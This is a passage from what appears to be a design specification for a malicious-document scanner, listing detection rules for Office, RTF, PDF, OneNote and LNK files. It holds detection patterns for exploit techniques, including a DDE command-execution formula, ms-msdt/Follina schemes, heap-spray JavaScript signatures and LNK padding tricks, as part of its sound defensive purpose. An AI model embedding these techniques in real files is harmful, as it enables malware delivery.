- **Logic:** Hit if `olevba.VBA_Parser.detect_vba_stomping()` returns True. Additional heuristic: the module stream exists and the P-code part is ≥ 1 KB, but the decompressed source is < 50 bytes or consists only of `Attribute` lines.
- **Rationale:** Deliberately misleading tools that look at the source (EvilClippy); not seen in legitimate documents.
- **FP:** Low.

#### OFF-008 — Excel 4.0 (XLM) macro sheet
`Type:` office (xls, xlsx/xlsm/xlsb) · `Sev.:` medium → high: an `Auto_Open`/`Auto_Close` defined name or an `EXEC`/`CALL`/`REGISTER` formula is present → critical: `Auto_Open` **and** a `veryHidden` macro sheet **and** an `EXEC`/`CALL`/`REGISTER` formula together (a hidden auto-running XLM dropper; ANALYST_REVIEW S7) · `Cat.:` capability (`11.3/capability/autoexec_doc`, `dedup_key: autoexec`) · `ATT&CK:` T1059, T1564 · `Lib:` oletools · `Priority:` MVP · `CL:` 4.6 C
- **Logic:** OLE2 (BIFF8): in the `Workbook` stream, a `BOUNDSHEET` record (0x0085) with sheet type = 0x01 (macro sheet) or 0x06; the visibility field 0x01 hidden, 0x02 very hidden is written to the evidence. A built-in `Auto_Open` (0x01) in a `NAME` record. OOXML: an `xl/macrosheets/` part; `<sheet ... state="veryHidden">` + a macrosheet relationship in `workbook.xml`; `definedName name="_xlnm.Auto_Open"`. In formula text: `=EXEC\(`, `=CALL\(`, `=REGISTER\(`, `=FORMULA\(`, `GET\.WORKSPACE\(`, `=HALT\(`.
- **Rationale:** XLM macros were used for a long time to evade detection.
- **FP:** Low-medium (old financial templates).

#### OFF-009 — Remote template injection
`Type:` ooxml · `Sev.:` high · `Cat.:` capability (`11.3/capability/autoexec_doc`, `dedup_key: remote_content`) · `ATT&CK:` T1221 · `Lib:` stdlib, defusedxml · `Priority:` MVP · `CL:` 4.6 D
- **Logic:** A Relationship in `word/_rels/settings.xml.rels` (and generally in `*.rels`) with `Type` `.../attachedTemplate`, `TargetMode="External"` and a `Target` value of `http(s)://`, `\\`, `file://`. Evidence: Target (defanged).
- **Rationale:** Pulling a macro-enabled template remotely without a macro in the document (CL 4.6 D).
- **FP:** Low (corporate template servers; these are allowlisted by internal FQDN).
- **Suppresses:** OFF-011, STR-010 (same Target).

#### OFF-010 — External relationship with a dangerous scheme (MSHTML / Follina class)
`Type:` ooxml, rtf · `Sev.:` critical · `Cat.:` capability (`11.3/capability/autoexec_doc`, `dedup_key: remote_content`) · `ATT&CK:` T1203, T1218 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.6 D
- **Logic:** The `mhtml:`, `ms-msdt:`, `search-ms:`, `ms-officecmd:`, `!x-usc:` schemes in any `.rels` Target or in `document.xml`; or an external relationship Target of type `oleObject` ending with `http(s)://…\.html?!` (the CVE-2021-40444 / CVE-2022-30190 pattern).
- **Rationale:** Known exploit chains; there is no explanation for these schemes appearing as external relationships in a legitimate document (CL 11.2 exploit structure).
- **FP:** Very low.
- **Suppresses:** STR-009, OFF-011.

#### OFF-011 — External relationships (oleObject / frame / image / hyperlink)
`Type:` ooxml · `Sev.:` low → medium: Target is UNC/WebDAV or `Type` ∈ {oleObject, frame, subDocument} · `Cat.:` capability (`dedup_key: remote_content`) · `ATT&CK:` T1221, T1187 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.6 D
- **Logic:** Relationships with `TargetMode="External"` in all `*.rels`. The `hyperlink` type on its own is low (very common in normal documents); an external `image` target is low; `oleObject`, `frame`, `subDocument`, `externalLinkPath` are medium; a UNC/WebDAV target is medium.
- **Rationale:** Remote content loading and NTLM leak risk.
- **FP:** High (hyperlinks), medium (others).
- **Suppresses:** STR-010 (same Target).

#### OFF-012 — DDE / DDEAUTO field
`Type:` office, rtf · `Sev.:` high · `Cat.:` capability (`11.3/capability/autoexec_doc`, `dedup_key: autoexec`) · `ATT&CK:` T1559.002 · `Lib:` oletools (msodde) / stdlib · `Priority:` MVP · `CL:` 4.6 D
- **Logic:** In OOXML `word/document.xml`, the `w:instrText` or `w:fldSimple w:instr` values are joined (a field code can be split across several runs) and `^\s*DDE(?:AUTO)?\b` is searched for; in Excel, `=\w+\|'[^']*'!` in a cell formula (e.g. `=cmd|' /c calc'!A1`) and `ddeService` in `xl/externalLinks/*.xml`. For OLE2 Word, `msodde.process_file()`. For RTF, `DDEAUTO` inside `\fldinst`.
- **Rationale:** A macro-less command execution method.
- **FP:** Low (old DDE integrations).

#### OFF-013 — Embedded OLE Package / Ole10Native (executable content)
`Type:` office, rtf · `Sev.:` medium → high: the embedded file name extension is in `EXEC_EXT` or the content's real type is in `EXEC_TYPES` · `Cat.:` delivery (`11.3/delivery/container_executable`, `dedup_key: embedded_exec`) · `ATT&CK:` T1027.009, T1204.002 · `Lib:` oletools (oleobj) · `Priority:` MVP · `CL:` 4.6 D
- **Logic:** `\x01Ole10Native` streams in OLE2; `oleObject*.bin` files under `word/embeddings/`, `xl/embeddings/`, `ppt/embeddings/` in OOXML are parsed. The file name, source path, temp path and content are extracted with `oleobj.OleNativeStream`; the content becomes a child. Evidence: embedded file name, size, real type.
- **Rationale:** Embedding an executable in a document (double-click social engineering).
- **FP:** Medium (PDF/Excel objects embedded in documents are normal; they do not drop below medium but are not escalated).

#### OFF-014 — Equation Editor object
`Type:` office, rtf · `Sev.:` critical → high only: object size < 32 bytes (an empty/template object) · `Cat.:` capability (`11.3/capability/injection_shellcode`, `dedup_key: exploit_equation`) · `ATT&CK:` T1203 · `Lib:` oletools · `Priority:` MVP · `CL:` 4.6 D, 4.7
- **Logic:** An OLE object with CLSID `{0002CE02-0000-0000-C000-000000000046}` (Equation.3) or `{0002CE03-...}`, or the ProgID/`\objclass` `Equation.3` / `Equation.2` / `Equation`; or an `Equation Native` stream. Evidence: CLSID, object size, presence of an MTEF header (`03 01 01 03 0A` etc.).
- **Severity note:** The base severity is **critical**; this catalog has a rare "downward base selection" here: an object with only the CLSID and empty content stays at high (the finding is produced once, with the level chosen according to the evidence).
- **Rationale:** Equation Editor was removed from Office in 2018; an Equation.3 object in a document today is practically only seen in exploitation of CVE-2017-11882/CVE-2018-0802 (CL 11.2 exploit structure).
- **FP:** Very low (pre-2018 maths documents).

#### OFF-015 — ActiveX controls
`Type:` office · `Sev.:` low → medium: ActiveX + an auto-exec event (the `_Layout`/`_Painted` events from OFF-002 in the same document's VBA) · `Cat.:` capability · `ATT&CK:` T1204.002 · `Lib:` oletools · `Priority:` MVP · `CL:` 4.6 D
- **Logic:** OOXML `activeX/activeX*.xml` (and `.bin`) parts; in OLE2, `\x03OCXNAME`/`\x01CompObj` under `ObjectPool` + known control CLSIDs (InkPicture `{13DE4A42-…}`, Frame, MultiPage, WebBrowser `{8856F961-340A-11D0-A96B-00C04FD705A2}`, Shell.Explorer). Evidence: CLSID list.
- **Rationale:** ActiveX events let a macro be triggered without `AutoOpen`.
- **FP:** Medium (corporate documents with form controls).

#### OFF-016 — Encrypted Office document
`Type:` office · `Sev.:` medium → high: can be opened with the VelvetSweatshop default password (Excel) · `Cat.:` delivery (`11.3/delivery/container_executable`) · `ATT&CK:` T1027.013 · `Lib:` olefile, msoffcrypto (for escalation) · `Priority:` MVP · `CL:` 4.6 A
- **Logic:** `EncryptionInfo` + `EncryptedPackage` streams in OLE2 (the encrypted container of OOXML) or a BIFF `FILEPASS` record (0x002F) / the Word FIB `fEncrypted` bit. If `msoffcrypto` is installed, `VelvetSweatshop` is tried first, then the PRD FR-14 password list; on success the decrypted content becomes a child. On failure dependent checks become `skipped:encrypted`.
- **Rationale:** Encryption evades gateway scanning; the password is usually in the e-mail body (CL 4.6 A). Encryption with VelvetSweatshop opens without asking the user for a password, so its only purpose is evasion.
- **FP:** Medium (confidential corporate documents).

#### OFF-017 — Hidden or very hidden worksheet / macro sheet
`Type:` office (Excel) · `Sev.:` low → medium: `veryHidden` · `Cat.:` structure · `ATT&CK:` T1564 · `Lib:` stdlib, olefile · `Priority:` MVP · `CL:` 4.6 C
- **Logic:** OOXML `workbook.xml` `<sheet state="hidden|veryHidden">`; BIFF `BOUNDSHEET` hsState 1/2. Macro sheets appear as evidence in OFF-008; this check also covers normal worksheets.
- **Rationale:** `veryHidden` cannot be opened from the interface; used to hide a payload or XLM formulas.
- **FP:** Medium (`hidden` is common).

#### OFF-018 — Persistence / system modification in a macro
`Type:` vba_source · `Sev.:` medium · `Cat.:` capability (`11.3/capability/persistence`, `dedup_key: persistence`) · `ATT&CK:` T1547.001, T1053.005, T1137 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.6 B
- **Logic:** `RegWrite`, `\.RegWrite\b`, the Startup folder (`Environ\("APPDATA"\).*Startup`), `Schedule\.Service`, `schtasks`, writing `Normal\.dotm` or `XLSTART` (Office persistence), the `AccessVBOM` registry key (`Security\\AccessVBOM`).
- **Rationale:** The macro making itself or the payload persistent.
- **FP:** Low-medium.
- **Suppresses:** STR-015.

#### OFF-019 — Action on a PowerPoint mouse event
`Type:` ooxml (pptx/ppsx) · `Sev.:` medium → high: the action is `ppaction://program` or a macro · `Cat.:` capability (`dedup_key: autoexec`) · `ATT&CK:` T1204.002 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.6 D
- **Logic:** `<a:hlinkMouseOver` or `<a:hlinkClick` with `action="ppaction://program"` / `ppaction://macro` / `ppaction://hlinkfile` in `ppt/slides/*.xml`; the relationship Target is executable.
- **Rationale:** Running a program when the mouse pointer hovers over something.
- **FP:** Low.

#### OFF-020 — Document metadata and lure indicators
`Type:` office · `Sev.:` info → low: an "enable content" lure phrase in the body text · `Cat.:` delivery · `ATT&CK:` T1566.001 · `Lib:` olefile, stdlib · `Priority:` MVP · `CL:` 4.6 D (Lure and metadata)
- **Logic:** `docProps/core.xml`/`app.xml` or OLE `SummaryInformation`: creator, lastModifiedBy, Company, Template, Application (evidence; user names are masked). Lure: in the document text (and image alt texts) `enable\s+(?:editing|content|macros)`, the Turkish equivalents `içeriği etkinleştir` and `düzenlemeyi etkinleştir`, `this document (?:was|is) (?:created|protected)`, `(?:protected|encrypted) (?:by|with) (?:DocuSign|Microsoft Office 365|Norton)`.
- **Rationale:** Metadata is a clustering pivot (info); an "enable the macro" instruction is explicit social engineering (low; meaningless without a macro, strengthened by CMB-002).
- **FP:** Low (lure phrases).

---

### 8.8 RTF

> `Type:` `rtf`. Parsing uses `oletools.rtfobj` (optional) or a simple stdlib tokenizer. The `\objdata` hex is normalised by removing control words and whitespace (CL 4.7 "obfuscated hex").

#### RTF-001 — Embedded OLE object
`Type:` rtf · `Sev.:` medium · `Cat.:` delivery (`dedup_key: embedded_exec`) · `ATT&CK:` T1027.009 · `Lib:` oletools / stdlib · `Priority:` MVP · `CL:` 4.7
- **Logic:** `\\object` + `\\objdata` groups are counted; the `\\objclass` value and `\\objupdate` (automatic update on open) are written to the evidence. Every object is decoded and made into a child (OLE1 `OLEVersion` + `FormatID` + ClassName + data). If `\\objupdate` is present, the note "loaded without user interaction" is added to the description.
- **Rationale:** Embedded objects are the main exploited mechanism of RTF.
- **FP:** Medium (RTFs with an embedded Excel table or image).

> **Note:** An Equation Editor object inside RTF is evaluated by **OFF-014** (its `Type` list contains `rtf`; per K2 no separate ID is given for the same question). In RTF the trigger is `\\objclass\s+Equation\.[23]` or the CLSID/ProgID in the decoded objdata. DDE fields are evaluated by OFF-012, Package objects by OFF-013.

#### RTF-002 — Remote template reference
`Type:` rtf · `Sev.:` high · `Cat.:` capability (`11.3/capability/autoexec_doc`, `dedup_key: remote_content`) · `ATT&CK:` T1221 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.7
- **Logic:** The `{\\\*\\template\s+([^}]{4,1024})}` group; hit if the value starts with `http(s)://`, `\\`, `file://`. Unicode/hex-escaped values (`\\u` and `\\'hh`) are decoded first.
- **Rationale:** Loading a remote template via RTF (T1221); pulling remote content without a macro.
- **FP:** Low.
- **Suppresses:** STR-010 (same target).

#### RTF-003 — OLE2Link / URL Moniker object
`Type:` rtf, office · `Sev.:` critical · `Cat.:` capability (`11.3/capability/autoexec_doc`, `dedup_key: remote_content`) · `ATT&CK:` T1203, T1221 · `Lib:` oletools / stdlib · `Priority:` MVP · `CL:` 4.7
- **Logic:** Object ClassName `OLE2Link`, or the URL Moniker CLSID `E0 C9 EA 79 F9 BA CE 11 8C 82 00 AA 00 4B A9 0B` (`{79EAC9E0-BAF9-11CE-8C82-00AA004BA90B}`) in the objdata, or the File Moniker `{00000303-0000-0000-C000-000000000046}` + an `http` URL; also `\\objautlink`. Evidence: CLSID and URL (defanged).
- **Rationale:** CVE-2017-0199 class: a remote HTA/template is loaded when the document opens.
- **FP:** Very low.

#### RTF-004 — RTF structure obfuscation
`Type:` rtf · `Sev.:` medium · `Cat.:` capability (`11.3/capability/layered_obfuscation`, `dedup_key: obfuscation`) · `ATT&CK:` T1027 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.7
- **Logic:** Indicators (≥ 2 required): (a) the header is `{\\rt` but not `{\\rtf1`; (b) group depth ≥ 100; (c) ≥ 20 control words or whitespace inserted between hex characters inside `\\objdata`; (d) raw binary content via `\\bin\d+`; (e) a ratio of unknown control words ≥ 30% (`\\[a-z]{1,32}` words not in the dictionary); (f) hex groups containing `%PDF`/`MZ` in `\\*\\` ignorable destinations.
- **Rationale:** Evading filters through parser differences (CL 4.7).
- **FP:** Low-medium.

#### RTF-005 — Weaponizer / known builder artefacts
`Type:` rtf · `Sev.:` high · `Cat.:` capability (`11.3/capability/yara_hunting`) · `ATT&CK:` T1203, T1588.005 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.7
- **Logic:** Constants specific to Royal Road and similar builders (`\\objw2180\\objh300` + an Equation object, the `8.t` file name string, `\\object\\objocx` + specific objclass patterns). The constant list is in `patterns/rtf_builders.yaml` (derived from community YARA rules; source in the meta).
- **Rationale:** Exploit builder traces; valuable for family/campaign clustering, insufficient for attribution on their own (CL 4.7).
- **FP:** Low.

---

### 8.9 PDF

> `Type:` `pdf`. In the MVP a lightweight stdlib PDF tokenizer is used: object boundaries (`\d+ \d+ obj` … `endobj`), streams (FlateDecode/ASCIIHex/ASCII85/LZW/RunLength unpacked), `/ObjStm` contents and name **normalisation** (`/J#61vaScript` → `/JavaScript`; CL 4.8). Counts follow the `pdfid` logic. `pikepdf`/`pypdf` are not used (no execution, but the attack surface would grow needlessly).

#### PDF-001 — Contains JavaScript
`Type:` pdf · `Sev.:` medium → high: `eval`/`unescape`/`String.fromCharCode` ≥ 3 in the JS or a single string ≥ 10 KB · `Cat.:` capability (`dedup_key: pdf_active`) · `ATT&CK:` T1059.007 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.8
- **Logic:** The count of `/JS` or `/JavaScript` among normalised names is ≥ 1. The JS source (string or stream) is extracted as a `pdf_js` child and enters the SCR checks.
- **Rationale:** Most legitimate PDFs contain no JS; there are exceptions such as form validation.
- **FP:** Medium (interactive forms).

#### PDF-002 — Automatic action on open
`Type:` pdf · `Sev.:` low → high: the `/OpenAction` or `/AA` target is JavaScript, `/Launch` or `/URI` · `Cat.:` capability (`11.3/capability/autoexec_doc`, `dedup_key: pdf_active`) · `ATT&CK:` T1204.002 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.8
- **Logic:** An `/OpenAction` or `/AA` dictionary is present. It is escalated if the target action type is `/S /JavaScript`, `/S /Launch`, `/S /URI`, `/S /SubmitForm`, `/S /GoToR`, `/S /GoToE`. Low if `/OpenAction` is only `/GoTo` (go to a page).
- **Rationale:** Triggering an action without user interaction.
- **FP:** Low (escalated), high (low: a `/GoTo` open view is normal).

#### PDF-003 — `/Launch` action
`Type:` pdf · `Sev.:` high → critical: the `/Launch` argument contains a LOLBin or `cmd /c`/`powershell` · `Cat.:` capability (`11.3/capability/download_cradle`, `dedup_key: lolbin_exec`) · `ATT&CK:` T1204.002, T1059 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.8
- **Logic:** A `/S\s*/Launch` action; the file and parameters in the `/F`, `/Win << /F … /P … >>` fields are written to the evidence and a `cmdline` child is produced.
- **Rationale:** An attempt to run a program directly from a PDF; legitimate use is very rare.
- **FP:** Low.

#### PDF-004 — Embedded file
`Type:` pdf · `Sev.:` low → high: the embedded file name is in `EXEC_EXT` or the content's real type is in `EXEC_TYPES` · `Cat.:` delivery (`11.3/delivery/container_executable`, `dedup_key: embedded_exec`) · `ATT&CK:` T1027.009 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.8
- **Logic:** `/EmbeddedFile` streams and `/Filespec` `/F`/`/UF` names. The content is unpacked and made into a child. PDF/A attachments (XML invoices: `factur-x.xml`, `ZUGFeRD-invoice.xml`) stay at low.
- **Rationale:** Using the PDF as a carrier.
- **FP:** Medium (e-invoice attachments, portfolio PDFs).

#### PDF-005 — External actions: `/URI`, `/SubmitForm`, `/GoToR`, `/GoToE`, `/ImportData`
`Type:` pdf · `Sev.:` info → medium: a single link annotation covers ≥ 50% of the page or the `/SubmitForm` target is an external URL · `Cat.:` delivery · `ATT&CK:` T1566.002 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.8
- **Logic:** Action types are counted; URIs are written to the evidence with STR-001 normalisation. "Full-page clickable area" detection is done by comparing the annotation `/Rect` field with the page `/MediaBox`.
- **Rationale:** Most phishing PDFs contain only a link (CL 4.8); the single giant link pattern is a phishing lure.
- **FP:** High (info), medium (medium).

#### PDF-006 — Dangerous or rare features (XFA / RichMedia / JBIG2 / Flash)
`Type:` pdf · `Sev.:` low → medium: `/RichMedia` or `/JBIG2Decode` together with `/JS` · `Cat.:` capability (`dedup_key: pdf_active`) · `ATT&CK:` T1203 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.8
- **Logic:** Normalised name counts: `/XFA`, `/RichMedia`, `/JBIG2Decode`, `/Flash`, `/3D`, `/Sound`, `/Movie`.
- **Rationale:** Historical exploit surfaces; JBIG2 especially in targeted attacks (CL 4.8 "parser exploit artefacts").
- **FP:** Medium (XFA forms and scanned JBIG2 documents are common; that is why it is low on its own).

#### PDF-007 — Name obfuscation (hex escapes)
`Type:` pdf · `Sev.:` medium → high: the escaped name normalises to `/JavaScript`, `/JS`, `/OpenAction`, `/Launch`, `/EmbeddedFile` · `Cat.:` capability (`11.3/capability/layered_obfuscation`, `dedup_key: obfuscation`) · `ATT&CK:` T1027 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.8
- **Logic:** Names matching `/[A-Za-z]*#[0-9A-Fa-f]{2}[A-Za-z#0-9A-Fa-f]*`; evidence if the normalised form differs. Names containing a space (`#20`) are normal in font names and are not counted.
- **Rationale:** Evading keyword-based filters.
- **FP:** Low.

#### PDF-008 — Data before the header / multiple versions / multiple `%%EOF`
`Type:` pdf · `Sev.:` low → medium: `%PDF` offset > 0 and the preceding data is a known magic (MZ, PK, HTML) · `Cat.:` structure · `ATT&CK:` T1027 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.8
- **Logic:** (a) `%PDF-` offset > 0 (≤ 1024); (b) `%%EOF` count ≥ 4 (more than 2 incremental updates); (c) ≥ 1 KB of data after the last `%%EOF` (the same evidence as GEN-008 — in that case GEN-008 is suppressed).
- **Rationale:** Parser differences and adding content afterwards (adding JS through an incremental update).
- **FP:** Medium (multiple `%%EOF` are normal in digitally signed PDFs; if there is a `/ByteRange` signature dictionary, (b) is not counted).
- **Suppresses:** GEN-008.

#### PDF-009 — Multi-layer filter chain / hiding in object streams
`Type:` pdf · `Sev.:` low → medium: `/JS` content in a stream with ≥ 3 filters · `Cat.:` capability (`dedup_key: obfuscation`) · `ATT&CK:` T1027 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.8
- **Logic:** Streams whose `/Filter [ … ]` array contains ≥ 3 filters; or active content (`/JS`, `/OpenAction`) appears only inside `/ObjStm`.
- **Rationale:** Unnecessary filter layers to strain analysis tools.
- **FP:** Medium.

#### PDF-010 — Exploit/heap spray pattern in JavaScript
`Type:` pdf_js · `Sev.:` high · `Cat.:` capability (`11.3/capability/injection_shellcode`, `dedup_key: pdf_active`) · `ATT&CK:` T1203, T1059.007 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.8
- **Logic:** `unescape\(\s*["']%u[0-9a-f]{4}`, `%u0c0c%u0c0c`, `%u9090`, `while\s*\(\s*\w+\.length\s*<\s*0x[0-9a-f]{5,}`, `util\.printf\(\s*["']%45000`, `Collab\.(?:getIcon|collectEmailInfo)`, `media\.newPlayer\(null\)`, `this\.exportDataObject\(.*nLaunch\s*:\s*[12]`, `app\.setTimeOut` + `eval`.
- **Rationale:** Known Acrobat exploit patterns and automatically opening an embedded file.
- **FP:** Low.

#### PDF-011 — QR code or single-image lure (phishing page)
`Type:` pdf · `Sev.:` low · `Cat.:` delivery · `ATT&CK:` T1566.001 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.8
- **Logic:** The document is ≤ 2 pages, the text content is < 200 characters and there is ≥ 1 image XObject; or the text contains `scan (?:the )?QR` or the Turkish equivalent `QR kodu okut`. (An optional `pyzbar` for QR decoding is evaluated in the NEXT phase; in the MVP only the structural heuristic.)
- **Rationale:** Quishing and image-based lures evade text filters.
- **FP:** Medium (scanned documents).

#### PDF-012 — Encrypted PDF
`Type:` pdf · `Sev.:` low → medium: encrypted and active content (JS/Launch/EmbeddedFile) is in encrypted streams · `Cat.:` delivery · `ATT&CK:` T1027.013 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.8
- **Logic:** `/Encrypt` in the trailer. If an empty user password (RC4/AES, `/U` validation) can be tried with the stdlib, the streams are decrypted; otherwise dependent checks become `skipped:encrypted`.
- **Rationale:** Encryption blocks static analysis; some legitimate PDFs use only an owner password to restrict copying (in that case the content can be decrypted and it stays low).
- **FP:** Medium.

---

### 8.10 ONE — OneNote

> `Type:` `onenote`. **Next phase** (PRD 2.2). In the MVP the GEN/STR checks run and GEN-021 produces a coverage gap finding. Context: in April 2023 (OneNote 2304) Microsoft blocked embedded files with dangerous extensions; the vector is low-volume (CL 4.9).

#### ONE-001 — Embedded file (FileDataStoreObject)
`Type:` onenote · `Sev.:` low → high: the embedded content's real type is in `EXEC_TYPES` or its name is in `EXEC_EXT` · `Cat.:` delivery (`11.3/delivery/container_executable`, `dedup_key: embedded_exec`) · `ATT&CK:` T1027.009, T1204.002 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.9
- **Logic:** The `FileDataStoreObject` guidHeader `E7 16 E3 BD 65 26 11 45 A4 C4 8D 4D 0B 7A 9E AC` is searched for; the data after the following `cbLength` (uint64) and 20 reserved bytes is extracted as a child (validated with the guidFooter `22 A7 FB 71 79 0F 0B 4A BB 13 89 92 56 42 6B 24`). Embedded file names are matched from UTF-16LE strings inside the `.one` (`\.(?:hta|vbs|js|wsf|bat|cmd|ps1|lnk|exe|chm|scr)\x00`).
- **Rationale:** The core technique of the 2023 campaigns.
- **FP:** Low (image/PDF attachments stay at low).

#### ONE-002 — "Double-click" lure over the embedded file
`Type:` onenote · `Sev.:` medium · `Cat.:` delivery · `ATT&CK:` T1566.001 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.9
- **Logic:** In a document where ONE-001 found an executable embedded file, the phrases `double[- ]click`, the Turkish equivalent `çift tıkla`, `click to view`, `open the attachment` in the UTF-16LE text, or ≥ 1 large embedded PNG/JPEG (≥ 50 KB).
- **Rationale:** A social engineering trigger. (It looks at the ONE-001 structure as a feature of the same artifact; since it does not look at a separate finding, it is not a CMB.)
- **FP:** Low.

---

### 8.11 LNK — Windows shortcut

> `Type:` `lnk`. Parsed with `LnkParse3` (optional; otherwise a minimal stdlib parse of the ShellLinkHeader + StringData is done, which is enough for the MVP). A `cmdline` child is produced by combining the LNK's **target + arguments**; script checks (SCR) are applied to this child. LNK checks look at the structural fields.

#### LNK-001 — Target is a LOLBin or script interpreter
`Type:` lnk · `Sev.:` high · `Cat.:` capability (`11.3/capability/download_cradle`, `dedup_key: lolbin_exec`) · `ATT&CK:` T1204.002, T1218 · `Lib:` LnkParse3 / stdlib · `Priority:` MVP · `CL:` 4.10
- **Logic:** The file name of the target path (the path resolved from LinkTargetIDList, LinkInfo `LocalBasePath`, `RELATIVE_PATH` or EnvironmentVariableDataBlock) is in the `LOLBINS` list (with or without `.exe`). Env forms such as `%COMSPEC%` and `%SystemRoot%\System32\WindowsPowerShell\...` are expanded before evaluation.
- **Rationale:** A shortcut opening a command interpreter rather than a document is the essence of LNK-based initial access (CL 4.10).
- **FP:** Medium (corporate administration shortcuts; rare in an e-mail/download context, though).

#### LNK-002 — Argument padding (CVE-2025-9491 / ZDI-CAN-25373)
`Type:` lnk · `Sev.:` high → critical: padding + a LOLBin target (the LNK-001 field of the same artifact) · `Cat.:` delivery (`11.3/delivery/double_ext_rtlo_icon`) · `ATT&CK:` T1027, T1036 · `Lib:` LnkParse3 / stdlib · `Priority:` MVP · `CL:` 4.10, 9.2
- **Logic:** ≥ 64 consecutive `0x20`, `0x09`, `0x0A`-`0x0D` characters at the start of `COMMAND_LINE_ARGUMENTS` **or** an argument length ≥ 260 characters with a whitespace ratio ≥ 50%. Evidence: padding length, the first 120 characters after the padding.
- **Rationale:** It has no purpose other than hiding the command in the Explorer Properties window (CL 4.10). Combined with a LOLBin it counts as evidence of malicious intent on its own (CL 10.1: "LNK padding + LOLBin").
- **FP:** Very low.

#### LNK-003 — Execution with a hidden window
`Type:` lnk · `Sev.:` medium · `Cat.:` capability · `ATT&CK:` T1564.003 · `Lib:` LnkParse3 / stdlib · `Priority:` MVP · `CL:` 4.10
- **Logic:** `ShowCommand == SW_SHOWMINNOACTIVE (7)` or `SW_SHOWMINIMIZED (2)` **and** the target is a LOLBin/script interpreter; or `-w(?:indowstyle)?\s+h`, `/min`, `--headless`, `vbHide` in the arguments.
- **Rationale:** Hiding the command window from the user.
- **FP:** Low-medium.

#### LNK-004 — Remote or imitation icon
`Type:` lnk · `Sev.:` medium → high: the icon path is UNC/WebDAV/URL · `Cat.:` delivery (`11.3/delivery/double_ext_rtlo_icon`) · `ATT&CK:` T1036.008, T1187, T1027.012 · `Lib:` LnkParse3 / stdlib · `Priority:` MVP · `CL:` 4.10
- **Logic:** `ICON_LOCATION` (or IconEnvironmentDataBlock): (a) starts with `\\\\`, `http`, `file://` → high; (b) while the target is a LOLBin, the icon shows a document/folder application: `shell32.dll` index ∈ {1, 3, 4, 70, 71, 134, 175, 267}, `imageres.dll`, `msedge.exe`, `AcroRd32.exe`, `WINWORD.EXE`, `EXCEL.EXE`, a `.pdf`/`.docx` file → medium.
- **Rationale:** Icon imitation is meant to deceive; a remote icon is additionally an NTLM leak.
- **FP:** Medium (in case b).
- **Suppresses:** STR-010 (same UNC).

#### LNK-005 — Data appended to the end of the LNK
`Type:` lnk · `Sev.:` medium → high: the appended data is a recognised format (PE/ZIP/CAB/script) or the arguments read the LNK itself (`findstr`, `Get-Content … -Tail`, `type`, `\.lnk` + `Seek`/`Skip`/`ReadAllBytes`) · `Cat.:` structure (`11.3/structure/high_entropy_stub`, `dedup_key: embedded_exec`) · `ATT&CK:` T1027.009 · `Lib:` LnkParse3 / stdlib · `Priority:` MVP · `CL:` 4.10
- **Logic:** The total size of the parsed structures (header + IDList + LinkInfo + StringData + ExtraData + terminal block `00 00 00 00`) is compared with the file size; hit if the difference is ≥ 64 bytes, and the appended data becomes a child.
- **Rationale:** An LNK extracting a payload from itself is a common APT technique (CL 4.10).
- **FP:** Low.
- **Suppresses:** GEN-008.

#### LNK-006 — UNC / WebDAV target or working directory
`Type:` lnk · `Sev.:` high · `Cat.:` capability (`dedup_key: remote_content`) · `ATT&CK:` T1105, T1187 · `Lib:` LnkParse3 / stdlib · `Priority:` MVP · `CL:` 4.10
- **Logic:** The target path, `WORKING_DIR` or the LinkInfo `NetName`/`CommonNetworkRelativeLink` field is in the form `\\host\...` or `\\host@SSL\DavWWWRoot\` and the host is external (FQDN or IP; NetBIOS-only names excluded, the STR-010 rule).
- **Rationale:** Executing directly from a remote share, and NTLM leakage.
- **FP:** Low-medium (internal FQDN shares via the allowlist).
- **Suppresses:** STR-010.

#### LNK-007 — Target vs. displayed name/extension mismatch
`Type:` lnk · `Sev.:` medium · `Cat.:` delivery (`11.3/delivery/double_ext_rtlo_icon`) · `ATT&CK:` T1036.008 · `Lib:` LnkParse3 / stdlib · `Priority:` MVP · `CL:` 4.10
- **Logic:** The extension of the LNK file name (after removing `.lnk`) or the `NAME_STRING` description contains a document extension (`DOC_EXT`), but the target is a LOLBin or an `EXEC_EXT` file. Example: `Invoice.pdf.lnk` → `powershell.exe`.
- **Rationale:** Making the user think they are opening a document.
- **FP:** Low.

#### LNK-008 — Builder / machine artefacts (TrackerDataBlock)
`Type:` lnk · `Sev.:` info · `Cat.:` meta · `ATT&CK:` — · `Lib:` LnkParse3 · `Priority:` MVP · `CL:` 4.10 (ExtraData)
- **Logic:** TrackerDataBlock `MachineID` (NetBIOS), the MAC address derived from the Droid volume/file GUIDs, LinkInfo volume serial and drive type, KnownFolder GUIDs, creation/access/write times. Reported as evidence; the MAC and machine name are **not masked** (they are attacker infrastructure), but the copy sent to the AI is subject to the redaction rules of document 03.
- **Rationale:** A CTI pivot linking LNKs produced on the same machine.
- **FP:** Not applicable.

---
### 8.12 SCR — Scripts (PowerShell, VBScript, JScript, BAT/CMD, HTA, WSF, sh, Python)

> `Type:` `script_group` + virtual types (`cmdline`, `html_script`, `pdf_js`). Language-independent checks (SCR-001..SCR-016) apply to all script types; patterns are kept in the registry as per-language sub-lists, but count as **a single ID** (K1/K2: same technique). Language-specific checks (SCR-017..) apply only to the relevant language.
>
